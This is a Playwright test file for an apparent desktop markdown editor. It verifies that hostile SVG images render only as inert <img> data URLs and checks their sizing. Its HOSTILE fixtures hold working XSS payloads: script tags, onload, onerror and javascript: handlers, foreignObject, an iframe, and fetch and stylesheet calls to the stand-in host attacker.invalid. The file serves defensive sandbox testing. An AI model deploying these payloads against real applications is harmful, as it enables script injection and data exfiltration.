// A local SVG draws only as the src of an <img>: a data: URL from image_data (src-tauri/src/service.rs, svg.rs).
// Nothing in the file may run script, load from the network, navigate, or reach the page as markup.
import { BASE, ROOT, editor, expect, modeButton, tabs, test, toolbar } from "./fixtures";

const NS = 'xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"';
const BOX = '<rect width="120" height="60" fill="#2a7"/>';
// What each hostile file tries; window.__pwned is set by anything that runs.
const HOSTILE: Record<string, string> = {
  script: `<svg ${NS} viewBox="0 0 120 60">${BOX}<script>top.__pwned = "script"; fetch("https://attacker.invalid/script");</script></svg>`,
  onload: `<svg ${NS} viewBox="0 0 120 60" onload="top.__pwned = 'onload'; fetch('https://attacker.invalid/onload')">${BOX}<rect width="9" height="9" onclick="top.__pwned = 'onclick'"/></svg>`,
  remote: `<svg ${NS} viewBox="0 0 120 60">${BOX}<image href="https://attacker.invalid/image.png" width="60" height="60"/><image xlink:href="https://attacker.invalid/xlink.png" width="60" height="60"/><use href="https://attacker.invalid/sprite.svg#a"/><use xlink:href="https://attacker.invalid/xsprite.svg#a"/></svg>`,
  link: `<svg ${NS} viewBox="0 0 120 60"><a href="https://attacker.invalid/link">${BOX}</a><a xlink:href="javascript:top.__pwned='link'"><rect x="60" width="60" height="60"/></a></svg>`,
  foreign: `<svg ${NS} viewBox="0 0 120 60">${BOX}<foreignObject width="120" height="60"><div xmlns="http://www.w3.org/1999/xhtml">Inside foreign markup<img src="https://attacker.invalid/foreign.png" onerror="top.__pwned = 'foreign'"/><iframe src="https://attacker.invalid/frame"></iframe><script>top.__pwned = "foreign script"</script></div></foreignObject></svg>`,
  style: `<?xml-stylesheet href="https://attacker.invalid/sheet.css"?><svg ${NS} viewBox="0 0 120 60"><style>@import url("https://attacker.invalid/import.css"); @font-face { font-family: X; src: url("https://attacker.invalid/font.woff2"); } text { font-family: X; } rect { fill: url("https://attacker.invalid/paint.svg#p"); }</style>${BOX}<text y="40">styled</text></svg>`,
};
const NAMES = Object.keys(HOSTILE);
const DOC = `${ROOT}/hostile.md`;
const TEXT = `# Hostile\n\n${NAMES.map((name) => `![${name}](hostile/${name}.svg)`).join("\n\n")}\n\n<p><img src="hostile/link.svg" alt="html link"></p>\n\nThe end.\n`;
const files = Object.fromEntries(NAMES.map((name) => [`${ROOT}/hostile/${name}.svg`, ""]));
const images = Object.fromEntries(NAMES.map((name) => [`${ROOT}/hostile/${name}.svg`, { url: "data:image/svg+xml;base64," + Buffer.from(HOSTILE[name]).toString("base64"), size: [120, 60] as [number, number] }]));

test.describe("hostile SVG images", () => {
  test.use({ config: { ...BASE, files: { ...BASE.files, ...files, [DOC]: TEXT }, images, open: [DOC] } });

  test("draw as images only: no script runs, no request leaves, nothing navigates, no markup enters the page", async ({ page, mock, baseURL }) => {
    const dialogs: string[] = [], away: string[] = [], popups: string[] = [];
    page.on("dialog", (dialog) => { dialogs.push(dialog.message()); void dialog.dismiss(); });
    page.on("popup", (popup) => popups.push(popup.url()));
    page.on("request", (request) => { if (!request.url().startsWith(baseURL!) && !request.url().startsWith("data:")) away.push(request.url()); });
    await page.route("**/*attacker.invalid*/**", (route) => { away.push(route.request().url()); return route.abort(); });
    // The fixture drew the page before these were watching; draw it again from the start under them.
    await page.reload();
    const url = page.url();
    const page_ = editor(page);
    await expect(page_.getByText("The end.")).toBeVisible();
    await mock.waitForCall("image_data", NAMES.length + 1);

    for (const mode of ["Read", "Edit"] as const) {
      await modeButton(page, mode).click();
      const drawn = page_.locator('img[src^="data:image/svg+xml;base64,"]');
      // Each file draws, at its viewBox size; the raw HTML image draws only while reading.
      await expect(drawn).toHaveCount(mode === "Read" ? NAMES.length + 1 : NAMES.length);
      for (const image of await drawn.all()) {
        await expect.poll(() => image.evaluate((img: HTMLImageElement) => img.complete && img.naturalWidth > 0)).toBe(true);
        expect(await image.evaluate((img: HTMLImageElement) => [img.width, img.height])).toEqual([120, 60]);
        await image.hover();
        await image.click();
        await image.dblclick();
        await image.click({ position: { x: 3, y: 3 } });
      }
      // Keys on a selected image while reading; in Edit they would be edits.
      if (mode === "Read") { await page.keyboard.press("Enter"); await page.keyboard.press("Escape"); }
    }
    await page.waitForTimeout(500);

    expect(await page.evaluate(() => (window as unknown as { __pwned?: unknown }).__pwned)).toBeUndefined();
    expect(dialogs).toEqual([]);
    expect(popups).toEqual([]);
    expect(away).toEqual([]);
    expect(page.url()).toBe(url);
    expect(await mock.calls("open_link")).toEqual([]);
    // Only image elements carry the files; none of their markup or text is in the page.
    const found = await page.evaluate(() => {
      const bad: string[] = [];
      // The app is everything under #root; its own module script sits beside it.
      for (const element of document.getElementById("root")!.querySelectorAll("*")) {
        for (const attribute of element.attributes) if (attribute.value.includes("svg+xml") && element.localName !== "img") bad.push(`${element.localName}@${attribute.name}`);
        if (["foreignobject", "foreignObject", "script", "iframe", "object", "embed", "use", "image"].includes(element.localName)) bad.push(element.localName);
      }
      if (document.documentElement.outerHTML.includes("attacker.invalid")) bad.push("attacker.invalid");
      if (document.body.innerText.includes("Inside foreign markup")) bad.push("foreign text");
      return bad;
    });
    expect(found).toEqual([]);
    expect((await mock.calls("image_data")).every((call) => /^hostile\/\w+\.svg$/.test(call.args.reference as string))).toBe(true);
    await expect(tabs(page).getByRole("img")).toHaveCount(0);
    await expect(toolbar(page).getByRole("button", { name: /^Save/ })).toHaveCount(0);
    expect(await mock.documentWrites()).toEqual([]);
    expect(await mock.disk(DOC)).toBe(TEXT);
  });

  test("the files are hostile: parsed as markup in a plain page, they run and reach out", async ({ page }) => {
    const plain = await page.context().newPage();
    const away: string[] = [];
    await plain.route("**/*attacker.invalid*/**", (route) => { away.push(new URL(route.request().url()).pathname); return route.abort(); });
    for (const name of ["script", "onload", "foreign"]) {
      await plain.setContent(`<!doctype html><body>${HOSTILE[name].replace(/^<\?xml-stylesheet[^>]*>/, "")}</body>`);
      await expect.poll(() => plain.evaluate(() => (window as unknown as { __pwned?: string }).__pwned)).toContain(name);
    }
    await plain.setContent(`<!doctype html><body>${HOSTILE.remote}${HOSTILE.style}</body>`);
    await expect.poll(() => away).toEqual(expect.arrayContaining(["/image.png", "/import.css"]));
    await plain.close();
  });
});

const SIZES = `${ROOT}/sizes.md`;
const SIZED: Record<string, { svg: string; size: [number, number] | null }> = {
  // As service.rs reports: the viewBox size only when the root gives no width or height.
  diagram: { svg: `<svg ${NS} width="100%" viewBox="0 0 400 100">${BOX}</svg>`, size: [400, 100] },
  huge: { svg: `<svg ${NS} viewBox="0 0 8000 400">${BOX}</svg>`, size: [8000, 400] },
  badge: { svg: `<svg ${NS} width="90" height="20">${BOX}</svg>`, size: null },
  bare: { svg: `<svg ${NS}>${BOX}</svg>`, size: null },
};
const SIZES_TEXT = `# Sizes\n\n${Object.keys(SIZED).map((name) => `![${name}](${name}.svg)`).join("\n\n")}\n\n![refused](refused.svg)\n\n![remote](https://attacker.invalid/remote.svg)\n\n<p><img src="diagram.svg" alt="html diagram"> <img src="diagram.svg" alt="html sized" width="50"></p>\n`;

test.describe("SVG sizes", () => {
  test.use({
    config: {
      ...BASE,
      files: { ...BASE.files, [SIZES]: SIZES_TEXT, ...Object.fromEntries(Object.keys(SIZED).map((name) => [`${ROOT}/${name}.svg`, ""])) },
      images: Object.fromEntries(Object.entries(SIZED).map(([name, { svg, size }]) => [`${ROOT}/${name}.svg`, { url: "data:image/svg+xml;base64," + Buffer.from(svg).toString("base64"), size }])),
      open: [SIZES],
    },
  });

  test("an SVG draws at its own size, its viewBox's, or the default, within the column; a refused or remote one says so", async ({ page, mock }) => {
    await page.setViewportSize({ width: 1003, height: 900 });
    const page_ = editor(page);
    const box = async (alt: string) => {
      const image = page_.getByAltText(alt, { exact: true });
      await expect.poll(() => image.evaluate((img: HTMLImageElement) => img.complete && img.naturalWidth > 0)).toBe(true);
      return image.evaluate((img: HTMLImageElement) => { const rect = img.getBoundingClientRect(); return [Math.round(rect.width), Math.round(rect.height)]; });
    };
    const column = await page_.evaluate((root) => root.clientWidth);
    expect(await box("diagram")).toEqual([400, 100]);
    expect(await box("badge")).toEqual([90, 20]);
    expect(await box("bare")).toEqual([300, 150]);
    // Wider than the column: capped to it, keeping its proportions; never past it.
    const [width, height] = await box("huge");
    expect(width).toBeLessThanOrEqual(column);
    expect(width).toBeGreaterThan(column / 2);
    expect(Math.abs(height - width / 20)).toBeLessThanOrEqual(1);
    expect(await box("html diagram")).toEqual([400, 100]);
    expect((await box("html sized"))[0]).toBe(50);
    // The same failure text as any image.
    for (const alt of ["refused", "remote"]) {
      const failed = page_.getByAltText(`${alt} (image unavailable or outside allowed folders)`);
      await expect(failed).toHaveCount(1);
      expect(await failed.getAttribute("src")).toBeNull();
    }
    expect(await mock.documentWrites()).toEqual([]);
    expect(await mock.disk(SIZES)).toBe(SIZES_TEXT);
  });
});
